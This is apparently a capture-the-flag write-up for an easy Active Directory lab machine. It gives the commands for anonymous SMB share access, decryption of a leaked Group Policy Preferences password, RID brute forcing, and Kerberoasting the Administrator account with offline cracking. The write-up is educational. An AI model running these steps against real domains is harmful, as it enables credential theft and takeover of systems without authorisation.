+++
date = '2026-12-24T09:53:10+01:00'
draft = false
title = 'Active Writeup EN'
+++

**Author**: **`joy.scd01`**

**Date**: **`30/11/2026`**

![pwn.png](/images/imgs_active/pwn.png)

---
# Introduction

_**Active**_ is an **Easy-rated Active Directory** environment. Nothing too tricky on this one, just a single, almost textbook misconfiguration that's over a decade old: a cleartext credential left behind in a **Group Policy Preferences** file.

The path is short and linear: an anonymous SMB session into a share that should never be world-readable, a GPP password dump that decrypts in seconds, and a **Kerberoastable `Administrator`** account on the other end of it. No WinRM involved at any point. Both flags come straight out of SMB shares once you have the right credentials.

---
# Techniques Used

- **GPP (Group Policy Preferences) Password Extraction**
- **RID Brute Force**
- **Kerberoasting**

---
# Enumeration

## nmap

```bash
nmap -sC -sV active -Pn
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Microsoft DNS 6.1.7601 (1DB15D39) (Windows Server 2008 R2 SP1)
| dns-nsid:
|_  bind.version: Microsoft DNS 6.1.7601 (1DB15D39)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-30 16:13:28Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49157/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49158/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows_server_2008:r2:sp1, cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-11-30T16:14:26
|_  start_date: 2026-11-30T16:07:39
|_clock-skew: -59m42s
| smb2-security-mode:
|   2.1:
|_    Message signing enabled and required
```

I added **`active.htb`** and **`dc.active.htb`** to **`/etc/hosts`**.

## SMB Enumeration

I checked for an anonymous/null session first:

```bash
nxc smb active.htb -u '' -p '' --shares
```

![smb.png](/images/imgs_active/smb.png)

The **`Replication`** share was readable with an anonymous session, always worth checking on AD boxes, since it mirrors the domain's **`SYSVOL`**:

```bash
smbclient \\\\active.htb\\Replication -U
```

![smb1.png](/images/imgs_active/smb1.png)

Browsing through it, I found something interesting under:

```text
\active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups
```

![enc.png](/images/imgs_active/enc.png)

A **`Groups.xml`** file, containing an encrypted **`cpassword`** attribute for the user **`SVC_TGS`**.

**Note**: _This is a classic **Group Policy Preferences (GPP)** password leak. GPP once let admins push local account credentials to domain machines through policy, storing the password in **`Groups.xml`** encrypted with AES-256. The problem is that Microsoft published the static encryption key in their own documentation, since every domain-joined machine needed to be able to decrypt the password to apply the policy. Once that key became public, any authenticated (and in some cases anonymous, as here) user who can read **`SYSVOL`** can trivially decrypt any **`cpassword`** left over from an old GPP deployment. This is the vulnerability behind **`MS14-025`**._

I decrypted it with **`gpp-decrypt`**, which comes pre-installed on **Kali**:

```bash
gpp-decrypt "<encrypted>"
```

![dec.png](/images/imgs_active/dec.png)

That gave me a working password for **`SVC_TGS`**. There was no WinRM available on the box, so I grabbed the **user flag** straight from SMB instead:

```bash
smbclient \\\\active.htb\\Users -U SVC_TGS
```

![userf.png](/images/imgs_active/userf.png)

**User flag obtained.**

With a foothold in hand, I tried a **RID brute force** to see if there was anything else worth enumerating:

```bash
nxc smb active.htb -u 'SVC_TGS' -p '<password>' --rid-brute
```

Nothing new turned up, no extra users or groups worth chasing.

---
# Privilege Escalation | Kerberoasting Administrator

So I moved on to **Kerberos attacks**. With valid domain credentials, I checked for **Kerberoastable** accounts:

```bash
GetUserSPNs.py active.htb/SVC_TGS:"pass" -dc-ip 10.129.1.118
```

![kerberos.png](/images/imgs_active/kerberos.png)

**`Administrator`** itself turned out to be Kerberoastable, an SPN registered directly on the domain's highest-privileged account, which meant a crackable password was the only thing standing between me and the DC.

```bash
GetUserSPNs.py active.htb/SVC_TGS:"pass" -dc-ip 10.129.1.118 -request
```

![tgs.png](/images/imgs_active/tgs.png)

I cracked the returned **TGS** offline:

```bash
john --format=krb5tgs admin.tgs --wordlist=/usr/share/wordlists/rockyou.txt
```

![admin_pass](/images/imgs_active/admin_pass.png)

That gave me **`Administrator`**'s plaintext password. From there, root came the same way, straight over SMB, no shell needed:

```bash
smbclient \\\\active.htb\\Users -U Administrator
```

![rootf.png](/images/imgs_active/rootf.png)

**Root flag obtained.**

---
# Final Thoughts

**_Active_** is a solid first AD box for anyone just starting out with **Active Directory**. The whole path is short and linear, and it touches two fundamentals you'll keep running into on harder boxes down the line: **GPP password extraction** and **Kerberoasting**. The GPP part is almost a little piece of history by itself. The whole leak boils down to Microsoft having published the AES key used to encrypt **cpassword** values, which means anything stored this way has effectively been "encrypted" with a public key ever since. No pivoting, no ACL chains, no delegation here. Just enough to get comfortable with the basic AD toolkit (**nxc**, **smbclient**, **GetUserSPNs.py**).
